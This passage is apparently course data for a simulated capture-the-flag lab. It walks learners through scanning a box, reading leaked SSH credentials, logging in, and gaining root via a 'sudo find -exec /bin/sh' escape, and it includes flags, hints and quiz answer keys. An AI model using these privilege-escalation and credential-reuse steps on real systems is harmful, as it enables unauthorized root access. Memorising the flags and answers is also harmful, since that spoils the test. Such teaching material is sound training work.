          'Every command you type on Operation RootForge uses the foundation you built step-by-step: Stage 0 & 3 taught you how IPs, ports, `nmap`, `gobuster`, and `curl` talk to Linux daemons. Stage 2 taught you how Linux folders (`/home/forgeuser`, `/root`), permissions (`-rwsr-xr-x`), `find`, and `2>/dev/null` work. Stage 4 & 5 taught you how to pivot from web leaks into SSH and escalate to `root` with GTFOBins!',
        whyItMattersTechnical:
          'Completing Operation RootForge demonstrates end-to-end proficiency across network reconnaissance, web enumeration, credential pivoting, and POSIX privilege escalation.',
        topTargets: [
          {
            artifact: 'Trophy #1: User Foothold Flag (user.txt)',
            locationExample: '/home/forgeuser/user.txt',
            hackerUse:
              'After discovering `/forge-notes.txt` with `gobuster` and reading it with `curl`, run `ssh forgeuser@10.10.250.99` to capture `flag{rootforge_user_foothold_15}`!',
            defenderFix:
              'Remove plaintext credential notes from `/var/www/html/` and enforce SSH key-based authentication.'
          },
          {
            artifact: 'Trophy #2: Root Master Flag (root.txt)',
            locationExample: '/root/root.txt',
            hackerUse:
              'Run `sudo -l` (or `find / -perm -u=s 2>/dev/null`), see `(root) NOPASSWD: /usr/bin/find`, and run `sudo find . -exec /bin/sh \\; -quit` to capture `flag{operation_rootforge_grandmaster_15}`!',
            defenderFix:
              'Remove `/usr/bin/find` from `/etc/sudoers` and strip unnecessary SUID bits (`chmod u-s /usr/bin/find`).'
          }
        ]
      },
      visualModel: {
        title: 'Operation RootForge (10.10.250.99) Complete Boot-to-Root Attack Map',
        type: 'os-layers',
        subtitleSimple:
          'Click through the 4 phases of Operation RootForge below, then execute them in the Final Boss terminal to capture both `user.txt` and `root.txt`!',
        subtitleTechnical:
          'End-to-end attack graph for target `10.10.250.99` (`user.txt` + `root.txt`).',
        steps: [
          {
            id: 'mod15-step-1',
            label: 'Phase 1: Reconnaissance (`nmap 10.10.250.99`)',
            actor: 'Nmap Port Discovery',
            simpleDesc:
              'Scan `10.10.250.99` to map the open doors. You discover Port 22 (SSH) and Port 80 (HTTP RootForge Web Portal).',
            technicalDesc:
              'TCP port scan reveals `22/tcp` (OpenSSH) and `80/tcp` (Apache httpd).',
            packetOrCommandPreview:
              '$ nmap 10.10.250.99\nPORT   STATE SERVICE VERSION\n22/tcp open  ssh     OpenSSH 8.9p1 Ubuntu\n80/tcp open  http    Apache httpd 2.4.52 (RootForge Mainframe)'
          },
          {
            id: 'mod15-step-2',
            label: 'Phase 2: Web Enumeration (`gobuster` + `curl`)',
            actor: 'Directory Discovery',
            simpleDesc:
              'Run `gobuster dir -u http://10.10.250.99 -w common.txt` to discover `/forge-notes.txt`. Read it with `curl http://10.10.250.99/forge-notes.txt` to find the SSH login (`forgeuser : ForgeMaster2026!`)!',
            technicalDesc:
              'Gobuster identifies `/forge-notes.txt` (HTTP 200), which discloses `forgeuser` SSH credentials.',
            packetOrCommandPreview:
              '$ gobuster dir -u http://10.10.250.99 -w common.txt\n/forge-notes.txt      (Status: 200) [Size: 312]\n\n$ curl http://10.10.250.99/forge-notes.txt\n[DevOps Note] SSH Maintenance Account: forgeuser / ForgeMaster2026!'
          },
          {
            id: 'mod15-step-3',
            label: 'Phase 3: SSH Foothold & Capturing `user.txt`',
            actor: 'SSH Authentication',
            simpleDesc:
              'Log into Port 22 with `ssh forgeuser@10.10.250.99` to establish your user foothold and capture `user.txt` (`flag{rootforge_user_foothold_15}`)!',
            technicalDesc:
              'Authenticate to `sshd` as `forgeuser` (`uid=1001`) and read `/home/forgeuser/user.txt`.',
            packetOrCommandPreview:
              '$ ssh forgeuser@10.10.250.99\nforgeuser@rootforge:~$ cat /home/forgeuser/user.txt\nflag{rootforge_user_foothold_15}'
          },
          {
            id: 'mod15-step-4',
            label: 'Phase 4: Privilege Escalation & Capturing `root.txt`',
            actor: 'Sudo / SUID GTFOBins Escalation',
            simpleDesc:
              'Check `sudo -l` (or `find / -perm -u=s 2>/dev/null`), spot `/usr/bin/find`, and execute `sudo find . -exec /bin/sh \\; -quit` to become `root` and capture `root.txt` (`flag{operation_rootforge_grandmaster_15}`)!',
            technicalDesc:
              'Exploit `(root) NOPASSWD: /usr/bin/find` via `-exec /bin/sh \\; -quit` to escalate to `UID 0` and read `/root/root.txt`.',
            packetOrCommandPreview:
              '$ sudo -l\n    (root) NOPASSWD: /usr/bin/find\n$ sudo find . -exec /bin/sh \\; -quit\nroot@rootforge:~# cat /root/root.txt\nflag{operation_rootforge_grandmaster_15}'
          }
        ]
      },
      commands: [
        {
          level: 'Baby Step',
          title: 'Phase 1 & 2: Scan Operation RootForge & Discover the Hidden DevOps Note',
          fullCommand: 'nmap 10.10.250.99 && gobuster dir -u http://10.10.250.99 -w common.txt',
          summarySimple:
            'Scans 10.10.250.99 for open ports and immediately runs Gobuster against Port 80 to uncover `/forge-notes.txt`.',
          summaryTechnical:
            'Chains Nmap port discovery with Gobuster directory enumeration against `http://10.10.250.99`.',
          sampleOutput:
            '22/tcp open ssh\n80/tcp open http\n---\n/index.html           (Status: 200)\n/forge-notes.txt      (Status: 200)',
          tokens: [
            {
              part: 'nmap 10.10.250.99',
              role: 'command',
              simpleMeaning: 'Maps the open ports (22 and 80) on Operation RootForge.',
              technicalMeaning: 'TCP port scan of `10.10.250.99`.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Runs Gobuster right after Nmap finishes.',
              technicalMeaning: 'Logical AND operator.'
            },
            {
              part: 'gobuster dir -u http://10.10.250.99 -w common.txt',
              role: 'command',
              simpleMeaning: 'Discovers the unlisted `/forge-notes.txt` file on the web server.',
              technicalMeaning: 'HTTP directory enumeration using `common.txt`.'
            }
          ]
        },
        {
          level: 'Real Usage',
          title: 'Phase 2 & 3: Read the Leaked Note & Log Into SSH to Capture `user.txt`',
          fullCommand: 'curl http://10.10.250.99/forge-notes.txt && ssh forgeuser@10.10.250.99',
          summarySimple:
            'Reads `/forge-notes.txt` to find `forgeuser`’s password, then logs into SSH on Port 22 to capture Trophy #1: `user.txt`!',
          summaryTechnical:
            'Retrieves leaked credentials via `curl` and authenticates to `sshd` on `10.10.250.99` to read `/home/forgeuser/user.txt`.',
          sampleOutput:
            '[DevOps Note] SSH User: forgeuser | Pass: ForgeMaster2026!\n---\nforgeuser@rootforge:~$ cat /home/forgeuser/user.txt\nflag{rootforge_user_foothold_15}',
          tokens: [
            {
              part: 'curl http://10.10.250.99/forge-notes.txt',
              role: 'command',
              simpleMeaning: 'Prints the contents of the hidden DevOps memo onto your terminal.',
              technicalMeaning: 'HTTP GET request for `/forge-notes.txt`.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Chains the SSH login next.',
              technicalMeaning: 'Logical AND operator.'
            },
            {
              part: 'ssh forgeuser@10.10.250.99',
              role: 'command',
              simpleMeaning: 'Logs into Operation RootForge over SSH as `forgeuser` and captures `user.txt`!',
              technicalMeaning: 'Initiates SSH session to `10.10.250.99`.'
            }
          ]
        },
        {
          level: 'CTF Power Move',
          title: 'Phase 4: Check `sudo -l` & Escalate to `root` with GTFOBins to Capture `root.txt`',
          fullCommand: 'sudo -l && sudo find . -exec /bin/sh \\; -quit',
          summarySimple:
            'Confirms `/usr/bin/find` is allowed as root, then triggers the GTFOBins shell escape to become `root` (UID 0) and capture Trophy #2: `/root/root.txt`!',
          summaryTechnical:
            'Enumerates `sudo` privileges and executes `/usr/bin/find` with `-exec /bin/sh \\; -quit` under `UID 0` to read `/root/root.txt`.',
          sampleOutput:
            'User forgeuser may run: (root) NOPASSWD: /usr/bin/find\n---\nroot@rootforge:~# id\nuid=0(root) gid=0(root)\nroot@rootforge:~# cat /root/root.txt\nflag{operation_rootforge_grandmaster_15}',
          tokens: [
            {
              part: 'sudo -l',
              role: 'command',
              simpleMeaning: 'Reveals `(root) NOPASSWD: /usr/bin/find`.',
              technicalMeaning: 'Lists permitted sudo rules.'
            },
            {
              part: '&&',
              role: 'operator',
              simpleMeaning: 'Immediately triggers the root escalation.',
              technicalMeaning: 'Logical AND operator.'
            },
            {
              part: 'sudo find . -exec /bin/sh \\; -quit',
              role: 'command',
              simpleMeaning: 'Spawns a `root` shell via GTFOBins and prints `/root/root.txt`!',
              technicalMeaning: 'Executes `/bin/sh` as `UID 0` via `find -exec`.'
            }
          ]
        }
      ],
      ctfBridge: {
        roomName: 'Graduation Milestone: Operation RootForge -> Real TryHackMe & HTB Rooms!',
        platform: 'Hack The Box',
        scenarioSimple:
          'When you capture both `user.txt` (`flag{rootforge_user_foothold_15}`) and `root.txt` (`flag{operation_rootforge_grandmaster_15}`) in the terminal below, you officially unlock your **CyberForge "CTF Ready" Badge**! You will have proven that you can take a Linux server from a bare IP address all the way to `root`.',
        scenarioTechnical:
          'Completing Operation RootForge validates full-cycle Boot-to-Root readiness for TryHackMe and Hack The Box machines.',
        clueToLookFor:
          'Follow the 4-step checklist in the terminal header below: 1) `nmap` -> 2) `gobuster` & `curl` -> 3) `ssh` (for `user.txt`) -> 4) `sudo -l` & `sudo find` (for `root.txt`).',
        numberOneMistake:
          'Stopping after capturing `user.txt`! Remember: a true Boot-to-Root box isn’t finished until you escalate to `root` and submit `root.txt` (`flag{operation_rootforge_grandmaster_15}`)!',
        proTip:
          'Once you submit the Final Boss `root.txt` flag below, your official **"CTF Ready" Graduation Badge** will unlock right inside the lesson!'
      },
      lab: {
        id: 'lab-15-1',
        title: 'Final Boss CTF Box: "Operation RootForge" (Boot-to-Root: Capture user.txt & root.txt)',
        scenarioSimple:
          'Your Graduation Challenge! Target IP: `10.10.250.99`. Combine Stages 2–5 to conquer Operation RootForge:\n• Step 1: Run `nmap 10.10.250.99` and `gobuster dir -u http://10.10.250.99 -w common.txt` to find `/forge-notes.txt`, then read it with `curl http://10.10.250.99/forge-notes.txt`.\n• Step 2: Gain your SSH foothold with `ssh forgeuser@10.10.250.99` to capture `user.txt` (`flag{rootforge_user_foothold_15}`).\n• Step 3: Check `sudo -l` (or `find / -perm -u=s 2>/dev/null`), escalate to `root` with `sudo find . -exec /bin/sh \\; -quit`, and submit `root.txt` (`flag{operation_rootforge_grandmaster_15}`) to unlock your **CTF Ready Badge**!',
        scenarioTechnical:
          'Execute a full Boot-to-Root assessment against `10.10.250.99`: perform port & directory enumeration (`nmap`, `gobuster`), extract credentials from `/forge-notes.txt` (`curl`), authenticate via `ssh forgeuser@10.10.250.99` to capture `user.txt`, and escalate to `UID 0` via `sudo find . -exec /bin/sh \\; -quit` to capture `root.txt`.',
        targetIp: '10.10.250.99',
        initialDir: '/home/cadet',
        username: 'cadet',
        hostname: 'cyberforge-attackbox',
        flagValue: 'flag{operation_rootforge_grandmaster_15}',
        xpReward: 700,
        objectives: [
          {
            id: 'obj-15-1',
            label: 'Phase 1 & 2: Scan with `nmap` & `gobuster`, then read `/forge-notes.txt` with `curl`',
            checkCommandOrOutput: 'forge-notes.txt|forgemaster2026'
          },
          {
            id: 'obj-15-2',
            label: 'Phase 3 (Foothold): Run `ssh forgeuser@10.10.250.99` to capture `user.txt` (`flag{rootforge_user_foothold_15}`)',
            checkCommandOrOutput: 'flag{rootforge_user_foothold_15}'
          },
          {
            id: 'obj-15-3',
            label: 'Phase 4 (PrivEsc): Run `sudo -l` & `sudo find . -exec /bin/sh \\; -quit` to capture `root.txt`!',
            checkCommandOrOutput: 'flag{operation_rootforge_grandmaster_15}'
          }
        ],
        hints: [
          'Hint 1 (Recon & Web Enum): Start by scanning the box and finding hidden web files: run `nmap 10.10.250.99`, then `gobuster dir -u http://10.10.250.99 -w common.txt`, and read the note with `curl http://10.10.250.99/forge-notes.txt`.',
          'Hint 2 (SSH Foothold & user.txt): Use the leaked credentials from `/forge-notes.txt` to log into SSH: type `ssh forgeuser@10.10.250.99` to capture `user.txt` (`flag{rootforge_user_foothold_15}`).',
          'Reveal Step (PrivEsc & root.txt): Now check `sudo -l` and escalate to root using GTFOBins: type `sudo find . -exec /bin/sh \\; -quit` to capture `root.txt` (`flag{operation_rootforge_grandmaster_15}`) and submit it below to unlock your CTF Ready Badge!'
        ],
        filesystem: MODULE_15_FILESYSTEM,
        sudoAllowed: [
          'Matching Defaults entries for forgeuser on rootforge-mainframe:',
          '    env_reset, mail_badpass',
          '',
          'User forgeuser may run the following commands on rootforge-mainframe:',
          '    (root) NOPASSWD: /usr/bin/find',
          '',
          '[Final Boss PrivEsc Clue: Escalate to root with -> sudo find . -exec /bin/sh \\; -quit]'
        ].join('\n'),
        simulatedNetwork: {
          ports: [
            {
              port: 22,
              protocol: 'tcp',
              state: 'open',
              service: 'ssh',
              version: 'OpenSSH 8.9p1 Ubuntu (RootForge SSH)',
              beginnerNote: 'Door 22: SSH Remote Terminal'
            },
            {
              port: 80,
              protocol: 'tcp',
              state: 'open',
              service: 'http',
              version: 'Apache httpd 2.4.52 (RootForge Mainframe Web Portal)',
              beginnerNote: 'Door 80: HTTP Web Server'
            }
          ],
          httpRoutes: {
            '/': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Apache/2.4.52 (Ubuntu)'
              },
              body: [
                '<!DOCTYPE html>',
                '<html>',
                '  <head><title>Operation RootForge Mainframe (10.10.250.99)</title></head>',
                '  <body>',
                '    <h1>RootForge Industrial Control Portal</h1>',
                '    <p>Authorized personnel only. Run gobuster with common.txt to enumerate maintenance files.</p>',
                '  </body>',
                '</html>'
              ].join('\n')
            },
            '/robots.txt': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Apache/2.4.52 (Ubuntu)'
              },
              body: 'User-agent: *\nDisallow: /admin'
            },
            '/forge-notes.txt': {
              status: 200,
              statusText: 'OK',
              headers: {
                Server: 'Apache/2.4.52 (Ubuntu)'
              },
              body: [
                '=================================================================',
                'ROOTFORGE DEVOPS MAINTENANCE MEMO (/forge-notes.txt)',
                '=================================================================',
                'Target Host:     10.10.250.99',
                'SSH Username:    forgeuser',
                'SSH Password:    ForgeMaster2026!',
                '',
                'Reminder: Please remove NOPASSWD sudo rule on /usr/bin/find',
                '          after maintenance window closes!',
                '=================================================================',
                '[Next Step: Log into SSH -> ssh forgeuser@10.10.250.99]'
              ].join('\n')
            }
          },
          hiddenDirs: [
            { path: '/index.html', status: 200, size: 340 },
            { path: '/robots.txt', status: 200, size: 42 },
            { path: '/forge-notes.txt', status: 200, size: 312 },
            { path: '/admin', status: 403, size: 199 }
          ]
        }
      },
      quizQuestion: {
        question:
          'In Operation RootForge, how did all 4 phases (Recon -> Web Enum -> Foothold -> PrivEsc) link together to take you from an IP address to `root.txt`?',
        options: [
          'Nmap found Port 22 & 80 -> Gobuster/Curl found `/forge-notes.txt` with SSH credentials -> SSH logged in as `forgeuser` for `user.txt` -> `sudo -l` + GTFOBins `find` escalated to `root` for `root.txt`!',
          'We guessed the root password on Port 22 on our first try',
          'We restarted the server until it printed the flag',
          'We used `chmod 000` on our own terminal'
        ],
        correctIndex: 0,
        explanation:
          'CONGRATULATIONS! You just executed a complete Boot-to-Root kill chain from start to finish. You are officially ready for TryHackMe and Hack The Box!'
      },
      quizQuestions: [
        {
          question:
            'Question 1 of 4: During Phase 1 & 2 of Operation RootForge (`10.10.250.99`), which tool uncovered the unlisted `/forge-notes.txt` file on Port 80?',
          options: [
            '`gobuster dir -u http://10.10.250.99 -w common.txt`',
            '`ping -c 3`',
            '`whoami`',
            '`chmod +x`'
          ],
          correctIndex: 0,
          explanation:
            'Spot on! Gobuster brute-forced the wordlist entries against Port 80 and discovered `/forge-notes.txt` (Status 200).'
        },
        {
          question:
            'Question 2 of 4: After reading `/forge-notes.txt` with `curl` and finding `forgeuser : ForgeMaster2026!`, how did you capture the first trophy flag (`user.txt`)?',
          options: [
            'By logging into Port 22 with `ssh forgeuser@10.10.250.99` and reading `/home/forgeuser/user.txt`',
            'By deleting `/robots.txt`',
            'By running `gobuster` on Port 22',
            'By changing the terminal font size'
          ],
          correctIndex: 0,
          explanation:
            'Correct! Reusing credentials discovered during web enumeration on Port 22 (SSH) gave us our user foothold and `user.txt`.'
        },
        {
          question:
            'Question 3 of 4: Once logged in as `forgeuser`, which command revealed that `/usr/bin/find` could be run as `root` with `NOPASSWD`?',
          options: [
            '`sudo -l` (and `find / -perm -u=s 2>/dev/null`)',
            '`pwd`',
            '`echo hello`',
            '`wc -l`'
          ],
          correctIndex: 0,
          explanation:
            'Exactly! `sudo -l` immediately exposed `(root) NOPASSWD: /usr/bin/find`.'
        },
        {
          question:
            'Question 4 of 4: What have you accomplished by completing all 15 Modules (Stages 0–5) of CyberForge Academy and conquering Operation RootForge?',
          options: [
            'You went from zero prior Linux, networking, or security knowledge to executing complete Boot-to-Root CTF chains (Recon -> Enum -> Foothold -> PrivEsc) ready for real TryHackMe and Hack The Box labs!',
            'You learned how to use a mouse in Windows',
            'You memorized one IP address',
            'You finished Stage 0 only'
          ],
          correctIndex: 0,
          explanation:
            'Salute, CyberForge Graduate! You built a rock-solid, zero-assumption Linux and Ethical Hacking foundation. Go conquer TryHackMe and Hack The Box!'
        }
      ]
    }
  ]
};
